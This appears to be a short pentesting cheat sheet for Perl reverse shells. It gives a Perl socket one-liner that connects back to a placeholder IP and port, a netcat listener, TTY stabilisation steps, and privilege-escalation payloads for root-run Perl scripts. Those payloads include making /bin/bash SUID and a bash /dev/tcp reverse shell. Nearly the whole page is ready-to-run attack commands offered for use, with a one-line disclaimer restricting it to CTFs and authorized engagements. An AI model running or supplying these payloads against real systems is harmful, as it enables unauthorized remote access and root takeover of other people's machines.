# Perl Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

Perl is installed on nearly every Linux box, so this is a reliable fallback when Python is missing.

## Usage
Fill in your local IP (tun0 on HTB/THM) and port, then run the one-liner on the target.

```perl
perl -e 'use Socket;$i="IP";$p=PORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

## Stabilization
Turn the raw shell into an interactive TTY. Run these in order.

1. Spawn a pty on the target. If Python is missing, fall back to `script -qc /bin/bash /dev/null`.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

2. Background it with Ctrl+Z. On your local box, drop into raw mode and foreground it, then press Enter twice.

```bash
stty raw -echo; fg
```

3. Set the terminal type and size. Read your real values with `stty -a` in a separate local terminal.

```bash
export TERM=xterm
stty rows <ROWS> cols <COLS>
```

You now have a stable shell ready for enumeration and privilege escalation.

## Injection variant (privilege escalation)

When a `.pl` script or a CGI runs as root, add one of these to a `system()` or backtick sink.

Inside a perl script run as root:

```perl
system('chmod +s /bin/bash');
```

Local shell when you control a `perl -e`:

```perl
perl -e 'system("/bin/bash")'
```

Reverse shell:

```perl
system('bash -c "bash -i >& /dev/tcp/IP/PORT 0>&1"');
```
